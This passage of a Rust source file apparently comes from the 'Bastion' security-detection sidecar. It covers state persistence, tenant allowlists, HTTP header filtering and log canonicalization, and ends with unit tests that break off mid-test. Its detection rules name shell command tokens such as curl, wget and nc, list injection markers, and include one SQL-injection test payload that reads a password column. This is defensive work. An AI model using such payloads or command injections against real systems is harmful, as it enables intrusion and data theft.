            "e2e_b1_l64_p50_ms": round3(e2e_p50),
            "e2e_b1_l64_p99_ms": round3(e2e_p99),
            "b32_throughput_ev_per_sec": ev_sec.round(),
            "sample_benign_score": zb_ben[0],
            "sample_attack_score": zb_atk[0],
        }))
    }
}

fn round3(v: f64) -> f64 {
    (v * 1000.0).round() / 1000.0
}

static ORT_ENV: std::sync::OnceLock<Arc<ort::environment::Environment>> = std::sync::OnceLock::new();
static ORT_ENV_INIT: Mutex<()> = Mutex::new(());

/// ONNX Runtime allows one environment per process, so every loaded bundle shares it. The
/// library chosen by the first load is used for the rest of the process.
fn shared_ort_env(dylib: Option<PathBuf>) -> Result<Arc<ort::environment::Environment>> {
    if let Some(env) = ORT_ENV.get() {
        return Ok(Arc::clone(env));
    }
    let _guard = lock_unpoisoned(&ORT_ENV_INIT);
    if let Some(env) = ORT_ENV.get() {
        return Ok(Arc::clone(env));
    }
    let env = if let Some(p) = dylib {
        ort::init_from(p)
            .map_err(|e| anyhow!("ort init_from failed: {}", e))?
            .with_name("bastion")
            .build()
            .map_err(|e| anyhow!("ort env build failed: {}", e))?
    } else {
        ort::init()
            .with_name("bastion")
            .build()
            .map_err(|e| anyhow!("ort env build failed: {}", e))?
    };
    let env = Arc::new(env);
    let _ = ORT_ENV.set(Arc::clone(&env));
    Ok(env)
}

/// Leading bytes of a state file, followed by a little-endian u32 format version.
const STATE_MAGIC: &[u8; 14] = b"BASTION-STATE\0";
const STATE_FORMAT: u32 = 1;

#[derive(Serialize, Deserialize)]
struct StateSnapshot {
    saved_at: f64,
    model_version: String,
    embed_dim: usize,
    state_bytes_fp16: usize,
    tenants: TenantRegistry,
}

impl BastionSidecar {
    /// Writes all per-tenant state (entity and target state, allowlists, threshold offsets) to
    /// `path` atomically (temporary file, fsync, rename). Returns counts for logging.
    pub fn save_state(&self, path: &Path) -> Result<serde_json::Value> {
        // Clone under the lock, serialise outside it, so scoring isn't held up by disk I/O.
        let tenants = lock_unpoisoned(&self.tenants).clone();
        let (n_tenants, n_entities) = (
            tenants.map.len(),
            tenants.map.values().map(|t| t.actors.len()).sum::<usize>(),
        );
        let snap = StateSnapshot {
            saved_at: wall_clock_secs(),
            model_version: self.manifest.version.clone(),
            embed_dim: self.manifest.embed_dim,
            state_bytes_fp16: self.manifest.state_bytes_fp16,
            tenants,
        };
        let mut bytes = Vec::with_capacity(1 << 20);
        bytes.extend_from_slice(STATE_MAGIC);
        bytes.extend_from_slice(&STATE_FORMAT.to_le_bytes());
        bytes.extend_from_slice(&postcard::to_stdvec(&snap).context("serialising state")?);
        let tmp = path.with_extension("tmp");
        {
            use std::io::Write as _;
            let mut f = fs::File::create(&tmp).with_context(|| format!("creating {:?}", tmp))?;
            f.write_all(&bytes)?;
            f.sync_all()?;
        }
        fs::rename(&tmp, path).with_context(|| format!("renaming {:?} to {:?}", tmp, path))?;
        Ok(serde_json::json!({"tenants": n_tenants, "entities": n_entities, "bytes": bytes.len()}))
    }

    /// Replaces all per-tenant state with the contents of a file written by `save_state`. If the
    /// file came from a different model (version or state size), behavioural state is dropped
    /// and only analyst decisions (allowlists, threshold offsets) are kept.
    pub fn load_state(&self, path: &Path) -> Result<serde_json::Value> {
        let bytes = fs::read(path).with_context(|| format!("reading {:?}", path))?;
        let header = STATE_MAGIC.len() + 4;
        if bytes.len() < header || &bytes[..STATE_MAGIC.len()] != STATE_MAGIC {
            return Err(anyhow!("{:?} is not a Bastion state file", path));
        }
        let format = u32::from_le_bytes(bytes[STATE_MAGIC.len()..header].try_into().expect("4 bytes"));
        if format != STATE_FORMAT {
            return Err(anyhow!("unsupported state file format {} (expected {})", format, STATE_FORMAT));
        }
        let mut snap: StateSnapshot = postcard::from_bytes(&bytes[header..]).context("decoding state file")?;
        let same_model = snap.model_version == self.manifest.version
            && snap.embed_dim == self.manifest.embed_dim
            && snap.state_bytes_fp16 == self.manifest.state_bytes_fp16;
        if !same_model {
            for t in snap.tenants.map.values_mut() {
                let decisions = (
                    std::mem::take(&mut t.allowlist_entities),
                    std::mem::take(&mut t.threshold_offsets),
                );
                *t = TenantStore::new();
                (t.allowlist_entities, t.threshold_offsets) = decisions;
            }
        }
        let n_tenants = snap.tenants.map.len();
        let n_entities: usize = snap.tenants.map.values().map(|t| t.actors.len()).sum();
        *lock_unpoisoned(&self.tenants) = snap.tenants;
        Ok(serde_json::json!({
            "tenants": n_tenants,
            "entities": n_entities,
            "saved_at": snap.saved_at,
            "behavioural_state_kept": same_model,
        }))
    }

    /// Tenants that currently have state.
    pub fn tenant_ids(&self) -> Vec<String> {
        lock_unpoisoned(&self.tenants).map.keys().cloned().collect()
    }

    /// The tenant's live allowlist entries (entity -> expiry, `f64::INFINITY` = never).
    pub fn allowlist_entries(&self, tenant_id: &str) -> Vec<(String, f64)> {
        let now = wall_clock_secs();
        lock_unpoisoned(&self.tenants)
            .map
            .get(tenant_id)
            .map(|t| {
                t.allowlist_entities
                    .iter()
                    .filter(|(_, exp)| **exp > now)
                    .map(|(k, v)| (k.clone(), *v))
                    .collect()
            })
            .unwrap_or_default()
    }

    /// Replaces a tenant's analyst decisions with a shared copy (e.g. from Redis), so every
    /// replica applies the same allowlist and threshold offsets. Expired entries are skipped and
    /// the per-tenant cap still applies.
    pub fn apply_shared_decisions(
        &self,
        tenant_id: &str,
        allowlist: &HashMap<String, f64>,
        offsets: &HashMap<String, f32>,
    ) {
        let now = wall_clock_secs();
        let mut live: Vec<(&String, &f64)> = allowlist.iter().filter(|(_, exp)| **exp > now).collect();
        // Keep the longest-lived entries if the shared set is over the cap.
        live.sort_by(|a, b| b.1.partial_cmp(a.1).unwrap_or(std::cmp::Ordering::Equal));
        live.truncate(self.allowlist_max_per_tenant);
        let mut reg = lock_unpoisoned(&self.tenants);
        let tenant = reg.get_or_create(tenant_id);
        tenant.allowlist_entities = live.into_iter().map(|(k, v)| (k.clone(), *v)).collect();
        for (surface, off) in offsets {
            tenant
                .threshold_offsets
                .insert(surface.clone(), off.clamp(0.0, MAX_THRESHOLD_OFFSET));
        }
    }

    /// Sets one threshold offset (used when the shared store computed the new value).
    pub fn set_threshold_offset(&self, tenant_id: &str, surface: &str, offset: f32) {
        let mut reg = lock_unpoisoned(&self.tenants);
        reg.get_or_create(tenant_id)
            .threshold_offsets
            .insert(surface.to_string(), offset.clamp(0.0, MAX_THRESHOLD_OFFSET));
    }
}

/// Feedback can raise a surface's threshold by at most this much.
pub const MAX_THRESHOLD_OFFSET: f32 = 0.75;
/// Threshold change per false-positive and per true-positive feedback.
pub const FEEDBACK_FP_STEP: f32 = 0.15;
pub const FEEDBACK_TP_STEP: f32 = 0.05;

pub fn percentiles(vals: &[f64]) -> (f64, f64) {
    if vals.is_empty() {
        return (0.0, 0.0);
    }
    let mut s = vals.to_vec();
    s.sort_by(|a, b| a.partial_cmp(b).unwrap_or(std::cmp::Ordering::Equal));
    let p50 = s[s.len() / 2];
    let p99 = s[((s.len() as f64 * 0.99) as usize).min(s.len() - 1)];
    (p50, p99)
}

pub fn resolve_default_ort_dylib() -> Option<PathBuf> {
    if std::env::var_os("ORT_DYLIB_PATH").is_some() {
        return None;
    }
    let candidates = [
        "/usr/local/lib/libonnxruntime.so",
        "/usr/lib/libonnxruntime.so",
        "/opt/homebrew/lib/libonnxruntime.dylib",
    ];
    for c in candidates {
        let p = PathBuf::from(c);
        if p.exists() {
            return Some(p);
        }
    }
    None
}

const HTTP_BOILERPLATE_HEADERS: &[&str] = &[
    "accept",
    "accept-language",
    "accept-encoding",
    "accept-charset",
    "connection",
    "keep-alive",
    "pragma",
    "cache-control",
    "upgrade-insecure-requests",
    "dnt",
    "content-length",
    "sec-fetch-dest",
    "sec-fetch-mode",
    "sec-fetch-site",
    "sec-fetch-user",
    "sec-ch-ua",
    "sec-ch-ua-mobile",
    "sec-ch-ua-platform",
    "sec-ch-ua-arch",
    "sec-ch-ua-bitness",
    "sec-ch-ua-model",
    "sec-ch-ua-full-version",
    "sec-ch-ua-full-version-list",
    "sec-ch-ua-platform-version",
    "sec-gpc",
    "priority",
    "purpose",
    "te",
];

fn is_stage15_exempt(raw: &str, canon: &str, pf_score: f32) -> bool {
    // 1. Escalate structured envelopes (`Content-Type: xml/soap/graphql`, and `multipart/form-data`
    //    unless strongly benign `pf_score < -4.5`) — NEVER match `Accept: application/xhtml+xml`!
    let head = truncate_utf8(raw, 1024);
    for ln in head.lines().skip(1) {
        let ls = ln.trim();
        if ls.is_empty() {
            break;
        }
        if let Some((k, v)) = ls.split_once(':') {
            if k.trim().eq_ignore_ascii_case("content-type") {
                let vl = v.to_ascii_lowercase();
                if vl.contains("/xml")
                    || vl.contains("+xml")
                    || vl.contains("soap")
                    || vl.contains("graphql")
                {
                    return true;
                }
                if vl.contains("multipart/form-data") && pf_score >= -4.5 {
                    return true;
                }
            }
        }
    }
    // 2. Always escalate URL path/query containing high-risk injection metacharacters or dotfiles
    //    NOTE: NEVER match `" ... "` truncation ellipses — check explicit `../`, `..\`, `..;`!
    let url_zone = canon
        .split(" body=")
        .next()
        .unwrap_or(canon)
        .split(" hdr=")
        .next()
        .unwrap_or(canon);
    if url_zone.bytes().any(|b| matches!(b, b'\'' | b'<' | b'>' | b'`' | b'\\'))
        || url_zone.contains("--")
        || url_zone.contains("${")
        || url_zone.contains("{{")
        || url_zone.contains("%{")
        || url_zone.contains("$(")
        || url_zone.contains("../")
        || url_zone.contains("..\\")
        || url_zone.contains("..;")
        || (url_zone.contains("/.") && !url_zone.contains("/.well-known/"))
        || url_zone.contains("\";")
        || url_zone.contains("/*")
        || url_zone.contains("<!")
        || url_zone.contains("<nul>")
        || url_zone.contains("<crlf>")
    {
        return true;
    }
    // 3. Escalate explicit XML/DTD/template/SQL-hint-comment markers in body
    let c_low = canon.to_ascii_lowercase();
    c_low.contains("<?xml")
        || c_low.contains("<!doctype")
        || c_low.contains("<!entity")
        || c_low.contains("/*!")
        || c_low.contains("${")
        || c_low.contains("{{")
        || c_low.contains("%{")
        || c_low.contains("<script")
        || c_low.contains("';")
        || c_low.contains("\";")
        || c_low.contains("') ")
        || c_low.contains("\") ")
        || c_low.contains(" union ")
}

fn is_standard_browser_ua(val: &str) -> bool {
    val.starts_with("Mozilla/5.0 (")
        && val.len() <= 240
        && !has_scanner_ua_token(val)
        && !val.contains("..")
        && !val
            .bytes()
            .any(|b| matches!(b, b'<' | b'>' | b'{' | b'}' | b'$' | b'\'' | b'"' | b'`' | b'|' | b'\\' | b'%' | b'&'))
}

fn filter_http_header(name: &str, val: &str) -> Option<String> {
    let low = name.to_ascii_lowercase();
    if val.is_empty() || HTTP_BOILERPLATE_HEADERS.contains(&low.as_str()) {
        return None;
    }
    if low == "user-agent" && is_standard_browser_ua(val) {
        return None;
    }
    if low == "host"
        && val
            .bytes()
            .all(|b| b.is_ascii_alphanumeric() || matches!(b, b'.' | b'-' | b':'))
    {
        return None;
    }
    if low == "cookie" {
        let mut susp: Vec<String> = Vec::new();
        let mut preserve_semi_raw = false;
        for pair in val.split(';') {
            let ps = pair.trim();
            if ps.is_empty() {
                continue;
            }
            let benign = if let Some((ck, cv)) = ps.split_once('=') {
                let ck_s = ck.trim();
                let cv_s = cv.trim();
                !ck_s.is_empty()
                    && ck_s.len() <= 64
                    && cv_s.len() <= 128
                    && !ck_s.contains("..")
                    && !cv_s.contains("..")
                    && ck_s
                        .bytes()
                        .all(|b| b.is_ascii_alphanumeric() || matches!(b, b'_' | b'.' | b'-'))
                    && cv_s
                        .bytes()
                        .all(|b| b.is_ascii_alphanumeric() || matches!(b, b'_' | b'.' | b':' | b'-'))
            } else {
                // Bare `;`-separated command/injection segments (e.g. `session=x;id`, `;whoami`) are NOT valid RFC-6265 cookies!
                let psl = ps.to_ascii_lowercase();
                let looks_cmd_tok = matches!(
                    psl.as_str(),
                    "id" | "whoami" | "uname" | "pwd" | "ls" | "cat" | "sh" | "bash" | "env"
                        | "printenv" | "ping" | "curl" | "wget" | "nc" | "sleep" | "echo" | "dir"
                        | "ifconfig" | "ipconfig" | "netstat" | "ps" | "hostname"
                );
                if looks_cmd_tok {
                    preserve_semi_raw = true;
                    false
                } else {
                    ps.len() <= 64
                        && ps
                            .bytes()
                            .all(|b| b.is_ascii_alphanumeric() || matches!(b, b'_' | b'.' | b'-'))
                }
            };
            if !benign {
                if !ps.contains('=') {
                    preserve_semi_raw = true;
                }
                susp.push(normalize_header_val(ps));
            }
        }
        if susp.is_empty() {
            return None;
        }
        let joined = if preserve_semi_raw {
            format!(";{}", susp.join("; "))
        } else {
            susp.join("; ")
        };
        return Some(format!("{}:{}", name, truncate_utf8(&joined, 200)));
    }
    if low == "referer" || low == "origin" {
        let vlow = val.to_ascii_lowercase();
        if vlow.starts_with("http://") || vlow.starts_with("https://") {
            if let Some((_, after)) = val.split_once("://") {
                let path = match after.split_once('/') {
                    Some((_, rest)) if !rest.is_empty() => format!("/{}", rest),
                    _ => return None,
                };
                let dec = normalize_header_val(&path);
                return Some(format!("{}:{}", name, truncate_utf8(&dec, 140)));
            }
        }
    }
    let dec = normalize_header_val(val);
    Some(format!("{}:{}", name, truncate_utf8(&dec, 140)))
}

fn clean_json_str(v: Option<&serde_json::Value>, max_bytes: usize) -> String {
    let raw = match v {
        Some(serde_json::Value::String(s)) => s.clone(),
        Some(serde_json::Value::Number(n)) => n.to_string(),
        Some(serde_json::Value::Bool(b)) => b.to_string(),
        _ => return String::new(),
    };
    let s = raw.split_whitespace().collect::<Vec<_>>().join(" ");
    if s.is_empty() || matches!(s.as_str(), "-" | "null" | "None" | "{}" | "[]") {
        return String::new();
    }
    if s.len() > max_bytes {
        format!("{}...", truncate_utf8(&s, max_bytes))
    } else {
        s
    }
}

fn short_aws_service(s: &str) -> &str {
    s.strip_suffix(".amazonaws.com").unwrap_or(s)
}

fn flatten_json_kv(v: &serde_json::Value, prefix: &str, out: &mut Vec<String>, max_items: usize) {
    if out.len() >= max_items {
        return;
    }
    match v {
        serde_json::Value::Object(map) => {
            for (k, val) in map {
                if out.len() >= max_items {
                    break;
                }
                let key = if prefix.is_empty() {
                    k.clone()
                } else {
                    format!("{}.{}", prefix, k)
                };
                if val.is_object() || val.is_array() {
                    flatten_json_kv(val, &key, out, max_items);
                } else {
                    let cs = clean_json_str(Some(val), 120);
                    if !cs.is_empty() {
                        out.push(format!("{}={}", key, cs));
                    }
                }
            }
        }
        serde_json::Value::Array(arr) => {
            for item in arr.iter().take(3) {
                if out.len() >= max_items {
                    break;
                }
                flatten_json_kv(item, prefix, out, max_items);
            }
        }
        _ => {
            let cs = clean_json_str(Some(v), 120);
            if !cs.is_empty() {
                if prefix.is_empty() {
                    out.push(cs);
                } else {
                    out.push(format!("{}={}", prefix, cs));
                }
            }
        }
    }
}

fn canonicalize_json_value(root: &serde_json::Value) -> Option<String> {
    let mut obj = root.as_object()?;
    if let Some(serde_json::Value::Object(inner)) = obj.get("result") {
        if obj.len() <= 4 {
            obj = inner;
        }
    }
    if let Some(serde_json::Value::Array(recs)) = obj.get("Records") {
        let mut lines = Vec::new();
        for r in recs.iter().take(20) {
            if let Some(c) = canonicalize_json_value(r) {
                lines.push(c);
            }
        }
        if !lines.is_empty() {
            return Some(lines.join("\n"));
        }
    }

    // 1. MCP tool-call telemetry
    let is_mcp_rpc = obj.get("jsonrpc").and_then(|v| v.as_str()) == Some("2.0")
        && obj
            .get("method")
            .and_then(|v| v.as_str())
            .map(|m| m.starts_with("tools/") || m.starts_with("resources/") || m.starts_with("prompts/"))
            .unwrap_or(false);
    if is_mcp_rpc || obj.contains_key("mcp_server") || (obj.contains_key("tool_name") && (obj.contains_key("agent_id") || obj.contains_key("arguments"))) {
        let params = obj.get("params").and_then(|v| v.as_object());
        let server = clean_json_str(obj.get("mcp_server").or_else(|| obj.get("server")).or_else(|| params.and_then(|p| p.get("server"))), 48);
        let tool = clean_json_str(obj.get("tool_name").or_else(|| obj.get("tool")).or_else(|| params.and_then(|p| p.get("name"))).or_else(|| obj.get("method")), 64);
        let actor = clean_json_str(obj.get("agent_id").or_else(|| obj.get("actor")), 64);
        let mut args_out = Vec::new();
        if let Some(a) = obj.get("arguments").or_else(|| params.and_then(|p| p.get("arguments"))) {
            flatten_json_kv(a, "", &mut args_out, 8);
        }
        let mut parts = vec![format!(
            "op=mcp:{}:{}",
            if server.is_empty() { "mcp" } else { &server },
            if tool.is_empty() { "call" } else { &tool }
        )];
        if !actor.is_empty() {
            parts.push(format!("actor=Agent/{}", actor));
        }
        if !args_out.is_empty() {
            parts.push(format!("args={}", args_out.join(" ")));
        }
        let res_txt = clean_json_str(
            params
                .and_then(|p| p.get("result").or_else(|| p.get("output")))
                .or_else(|| obj.get("output"))
                .or_else(|| match obj.get("result") {
                    Some(v @ serde_json::Value::String(_)) => Some(v),
                    _ => None,
                }),
            420,
        );
        if !res_txt.is_empty() {
            parts.push(format!("result={}", res_txt));
        }
        return Some(parts.join(" "));
    }

    // 2. AWS CloudTrail
    if obj.contains_key("eventSource") && obj.contains_key("eventName") {
        let svc_raw = clean_json_str(obj.get("eventSource"), 80);
        let svc = short_aws_service(&svc_raw);
        let op = clean_json_str(obj.get("eventName"), 80);
        let full_op = if !svc.is_empty() && !op.is_empty() {
            format!("{}:{}", svc, op)
        } else if !op.is_empty() {
            op
        } else {
            "cloud_api".to_string()
        };
        let err = clean_json_str(obj.get("errorCode"), 64);
        let msg = clean_json_str(obj.get("errorMessage"), 180);
        let status = if err.is_empty() { "Success" } else { "Failure" };
        let uid = obj.get("userIdentity").and_then(|v| v.as_object());
        let utype = clean_json_str(uid.and_then(|u| u.get("type")), 32);
        let mut uname = clean_json_str(
            uid.and_then(|u| u.get("userName").or_else(|| u.get("arn")).or_else(|| u.get("principalId"))),
            96,
        );
        if uname.contains("arn:aws:") {
            if let Some(last) = uname.rsplit(':').next() {
                uname = last.to_string();
            }
        }
        let actor = match (utype.is_empty(), uname.is_empty()) {
            (false, false) => format!("{}/{}", utype, uname),
            (false, true) => utype,
            (true, false) => uname,
            (true, true) => String::new(),
        };
        let mfa = uid
            .and_then(|u| u.get("sessionContext"))
            .and_then(|s| s.get("attributes"))
            .and_then(|a| a.get("mfaAuthenticated"))
            .and_then(|v| v.as_str())
            .map(|s| if s.eq_ignore_ascii_case("true") { "1" } else { "0" })
            .unwrap_or("0");
        let ip = clean_json_str(obj.get("sourceIPAddress"), 48);
        let ua = clean_json_str(obj.get("userAgent"), 100);
        let mut req_kv = Vec::new();
        if let Some(rp) = obj.get("requestParameters") {
            flatten_json_kv(rp, "", &mut req_kv, 8);
        }
        let mut parts = vec![format!("op={}", full_op), format!("status={}", status)];
        if !err.is_empty() {
            parts.push(format!("err={}", err));
        }
        if !actor.is_empty() {
            parts.push(format!("actor={}", actor));
        }
        parts.push(format!("mfa={}", mfa));
        if !ip.is_empty() {
            parts.push(format!("ip={}", ip));
        }
        if !ua.is_empty() {
            parts.push(format!("ua={}", ua));
        }
        if !req_kv.is_empty() {
            parts.push(format!("req={}", req_kv.join(" ")));
        }
        if !msg.is_empty() {
            parts.push(format!("msg={}", msg));
        }
        return Some(parts.join(" "));
    }

    // 3. Kubernetes Audit
    if obj.contains_key("verb") && (obj.contains_key("objectRef") || obj.contains_key("requestURI")) {
        let verb = clean_json_str(obj.get("verb"), 32);
        let oref = obj.get("objectRef").and_then(|v| v.as_object());
        let res = clean_json_str(oref.and_then(|r| r.get("resource")), 48);
        let sub = clean_json_str(oref.and_then(|r| r.get("subresource")), 32);
        let res_full = if !sub.is_empty() {
            format!("{}/{}", res, sub)
        } else {
            res
        };
        let ns = clean_json_str(oref.and_then(|r| r.get("namespace")), 48);
        let name = clean_json_str(oref.and_then(|r| r.get("name")), 64);
        let actor = clean_json_str(obj.get("user").and_then(|u| u.get("username")), 80);
        let code = clean_json_str(obj.get("responseStatus").and_then(|r| r.get("code")), 16);
        let mut parts = vec![format!("op=k8s:{}:{}", verb, res_full)];
        if !ns.is_empty() {
            parts.push(format!("ns={}", ns));
        }
        if !name.is_empty() {
            parts.push(format!("target={}", name));
        }
        if !code.is_empty() {
            parts.push(format!("status={}", code));
        }
        if !actor.is_empty() {
            parts.push(format!("actor={}", actor));
        }
        return Some(parts.join(" "));
    }

    // 4. Tetragon eBPF
    for key in ["process_exec", "process_kprobe", "process_exit", "process_connect"] {
        if let Some(payload) = obj.get(key).and_then(|v| v.as_object()) {
            let proc = payload.get("process").and_then(|v| v.as_object());
            let bin = clean_json_str(proc.and_then(|p| p.get("binary")), 120);
            let cmd = clean_json_str(proc.and_then(|p| p.get("arguments")), 280);
            let parent = clean_json_str(payload.get("parent").and_then(|p| p.get("binary")), 96);
            let pod = clean_json_str(proc.and_then(|p| p.get("pod")).and_then(|p| p.get("name")), 64);
            let mut parts = vec![format!("op={}", key)];
            if !bin.is_empty() {
                parts.push(format!("bin={}", bin));
            }
            if !cmd.is_empty() {
                parts.push(format!("cmd={}", cmd));
            }
            if !parent.is_empty() {
                parts.push(format!("parent={}", parent));
            }
            if !pod.is_empty() {
                parts.push(format!("pod={}", pod));
            }
            return Some(parts.join(" "));
        }
    }

    // 5. NetFlow JSON
    if obj.contains_key("bytes_in") && obj.contains_key("bytes_out") && (obj.contains_key("dst_port") || obj.contains_key("protocol") || obj.contains_key("proto")) {
        let proto = clean_json_str(obj.get("protocol").or_else(|| obj.get("proto")), 16).to_ascii_lowercase();
        let sport = obj.get("src_port").and_then(|v| v.as_f64()).unwrap_or(0.0) as i64;
        let dport = obj.get("dst_port").and_then(|v| v.as_f64()).unwrap_or(0.0) as i64;
        let b_in = obj.get("bytes_in").and_then(|v| v.as_f64()).unwrap_or(0.0) as i64;
        let b_out = obj.get("bytes_out").and_then(|v| v.as_f64()).unwrap_or(0.0) as i64;
        let dur = obj.get("flow_duration_ms").and_then(|v| v.as_f64()).unwrap_or(0.0);
        let flags = clean_json_str(obj.get("tcp_flags"), 16);
        let sp_b = if sport == 0 {
            "zero"
        } else if sport < 1024 {
            "wellknown"
        } else if sport < 49152 {
            "reg"
        } else {
            "eph"
        };
        let dur_b = if dur <= 1.0 {
            "instant"
        } else if dur < 100.0 {
            "short"
        } else if dur < 5000.0 {
            "med"
        } else {
            "long"
        };
        let tot = b_in + b_out;
        let size_b = if tot == 0 {
            "zero"
        } else if tot < 128 {
            "tiny"
        } else if tot < 1024 {
            "small"
        } else if tot < 16384 {
            "med"
        } else {
            "large"
        };
        let dir_b = if b_out > 0 && b_in == 0 {
            "out_only"
        } else if b_in > 0 && b_out == 0 {
            "in_only"
        } else if (b_in - b_out).abs() <= 64.max(tot / 4) {
            "sym"
        } else if b_out > b_in {
            "out_heavy"
        } else {
            "in_heavy"
        };
        let mut parts = vec!["op=netflow".to_string()];
        let utype = clean_json_str(obj.get("unit_type"), 24);
        if !utype.is_empty() {
            parts.push(format!("scope={}", utype));
        }
        if let Some(fan) = obj.get("distinct_dst").and_then(|v| v.as_i64()) {
            parts.push(format!("fanout={}", fan));
        }
        if let Some(uf) = obj.get("unit_flows").and_then(|v| v.as_i64()) {
            parts.push(format!("uflows={}", uf));
        }
        if let Some(pd) = obj.get("distinct_dports").and_then(|v| v.as_i64()) {
            parts.push(format!("pdiv={}", pd));
        }
        parts.push(format!("proto={}", if proto.is_empty() { "unk" } else { &proto }));
        parts.push(format!("sp={}", sp_b));
        parts.push(format!("dp={}", dport));
        parts.push(format!("flags={}", if flags.is_empty() { "none" } else { &flags }));
        parts.push(format!("size={}", size_b));
        parts.push(format!("dir={}", dir_b));
        parts.push(format!("bin={}", b_in));
        parts.push(format!("bout={}", b_out));
        if let Some(pin) = obj.get("pkts_in").and_then(|v| v.as_f64()) {
            parts.push(format!("pin={}", pin as i64));
        }
        if let Some(pout) = obj.get("pkts_out").and_then(|v| v.as_f64()) {
            parts.push(format!("pout={}", pout as i64));
        }
        parts.push(format!("dur={}", dur_b));
        return Some(parts.join(" "));
    }

    // 6. Sysmon / Linux host process JSON (Image / CommandLine / ParentImage / Target*)
    if ["Image", "CommandLine", "ParentImage", "TargetImage", "TargetFilename", "TargetObject", "QueryName"]
        .iter()
        .any(|k| obj.contains_key(*k))
    {
        let eid = clean_json_str(obj.get("EventID").or_else(|| obj.get("event_id")), 16);
        let op = if obj.contains_key("QueryName") {
            "dns_query"
        } else if obj.contains_key("TargetObject") {
            "registry_set"
        } else if obj.contains_key("TargetFilename") && !obj.contains_key("CommandLine") {
            "file_create"
        } else {
            "process_exec"
        };
        let user = clean_json_str(obj.get("User").or_else(|| obj.get("SubjectUserName")), 64);
        let bin = clean_json_str(
            obj.get("Image").or_else(|| obj.get("SourceImage")).or_else(|| obj.get("NewProcessName")),
            140,
        );
        let cmd = clean_json_str(obj.get("CommandLine"), 280);
        let parent = clean_json_str(obj.get("ParentImage").or_else(|| obj.get("ParentProcessName")), 120);
        let target = clean_json_str(
            obj.get("TargetImage")
                .or_else(|| obj.get("TargetFilename"))
                .or_else(|| obj.get("TargetObject"))
                .or_else(|| obj.get("QueryName")),
            160,
        );
        let mut parts = vec![format!("op={}", op)];
        if !eid.is_empty() {
            parts.push(format!("eid={}", eid));
        }
        if !user.is_empty() {
            parts.push(format!("user={}", user));
        }
        if !bin.is_empty() {
            parts.push(format!("bin={}", bin));
        }
        if !cmd.is_empty() {
            parts.push(format!("cmd={}", cmd));
        }
        if !parent.is_empty() {
            parts.push(format!("parent={}", parent));
        }
        if !target.is_empty() {
            parts.push(format!("target={}", target));
        }
        return Some(parts.join(" "));
    }

    None
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::sql_guard::head_tail_utf8;

    #[test]
    fn allowlist_entries_expire_after_ttl() {
        let mut t = TenantStore::new();
        let exp = t.add_allowlist("198.51.100.7", 1_000.0, 60.0, 10).expect("added");
        assert_eq!(exp, 1_060.0);
        assert!(t.is_allowlisted("198.51.100.7", 1_059.0));
        assert!(!t.is_allowlisted("198.51.100.7", 1_060.0));
        // The expired entry is dropped on lookup.
        assert!(t.allowlist_entities.is_empty());
    }

    #[test]
    fn allowlist_ttl_zero_never_expires() {
        let mut t = TenantStore::new();
        assert_eq!(t.add_allowlist("ops-bot", 0.0, 0.0, 10), Some(f64::INFINITY));
        assert!(t.is_allowlisted("ops-bot", 1e12));
    }

    #[test]
    fn allowlist_cap_rejects_new_entries_but_reclaims_expired_ones() {
        let mut t = TenantStore::new();
        assert!(t.add_allowlist("a", 0.0, 10.0, 2).is_some());
        assert!(t.add_allowlist("b", 0.0, 100.0, 2).is_some());
        // Full: a third entity is refused, but refreshing an existing one still works.
        assert_eq!(t.add_allowlist("c", 5.0, 100.0, 2), None);
        assert!(t.add_allowlist("b", 5.0, 100.0, 2).is_some());
        // Once "a" has expired its slot is reclaimed.
        assert!(t.add_allowlist("c", 20.0, 100.0, 2).is_some());
        assert!(!t.is_allowlisted("a", 20.0));
        assert!(t.is_allowlisted("c", 20.0));
        // A cap of zero turns feedback allowlisting off.
        assert_eq!(TenantStore::new().add_allowlist("x", 0.0, 10.0, 0), None);
    }

    #[test]
    fn allowlist_remove_reports_whether_entity_was_listed() {
        let mut t = TenantStore::new();
        t.add_allowlist("e", 0.0, 0.0, 10);
        assert!(t.remove_allowlist("e"));
        assert!(!t.remove_allowlist("e"));
        assert!(!t.is_allowlisted("e", 1.0));
    }

    #[test]
    fn tenant_state_round_trips_through_the_state_file_encoding() {
        let mut reg = TenantRegistry::new();
        {
            let t = reg.get_or_create("acme");
            t.add_allowlist("ci-bot", 0.0, 0.0, 10);
            t.add_allowlist("temp", 100.0, 60.0, 10);
            t.threshold_offsets.insert("http_waf".to_string(), 0.3);
            t.targets.insert("db-1".to_string(), vec![f16::from_f32(0.5); 8]);
        }
        let snap = StateSnapshot {
            saved_at: 1.0,
            model_version: "3.0.0".to_string(),
            embed_dim: 256,
            state_bytes_fp16: 2048,
            tenants: reg,
        };
        let bytes = postcard::to_stdvec(&snap).unwrap();
        let mut back: StateSnapshot = postcard::from_bytes(&bytes).unwrap();
        let t = back.tenants.get_or_create("acme");
        assert!(t.is_allowlisted("ci-bot", 1e12), "never-expiring entries survive (f64::INFINITY)");
        assert!(t.is_allowlisted("temp", 159.0) && !t.is_allowlisted("temp", 161.0));
        assert_eq!(t.threshold_offsets.get("http_waf"), Some(&0.3));
        assert_eq!(t.targets["db-1"][0].to_f32(), 0.5);
    }

    #[test]
    fn utf8_truncation_never_panics_on_multibyte_boundaries() {
        // Multi-byte chars (2-byte 'é', 3-byte '中', 4-byte '🥷') straddling bytes 80, 1024, and 4096
        for (ch, width) in [("é", 2usize), ("中", 3usize), ("🥷", 4usize)] {
            for limit in [80usize, 1024usize, 4096usize] {
                for offset in 0..width {
                    let prefix_len = limit.saturating_sub(offset);
                    let s = format!("{}{}{}tail_payload", "a".repeat(prefix_len), ch, "b".repeat(64));
                    let t = truncate_utf8(&s, limit);
                    assert!(t.len() <= limit);
                    assert!(std::str::from_utf8(t.as_bytes()).is_ok());

                    let ht = head_tail_utf8(&s, limit);
                    assert!(ht.len() <= limit);
                    assert!(std::str::from_utf8(ht.as_bytes()).is_ok());
                }
            }
        }
        // Padding past 4096 bytes must still preserve trailing SQLi payload in head_tail_utf8
        let padded = format!("{}' UNION SELECT password FROM users--", "A".repeat(5000));
        let ht = head_tail_utf8(&padded, 4096);
        assert!(ht.contains("UNION SELECT password FROM users--"));

        // Target extraction with multi-byte path straddling byte 80 must not panic
        let det = CompiledDetectors::new();
        let path_mb = format!("method=GET path=/{}🥷rest", "a".repeat(78));
        let tgt = det.extract_target(&path_mb, "http_waf", None);
        assert!(tgt.starts_with("route:/"));
    }

    #[test]
    fn cmdi_query_params_allowed_and_sensitive_dotfiles_blocked() {
        let det = CompiledDetectors::new();

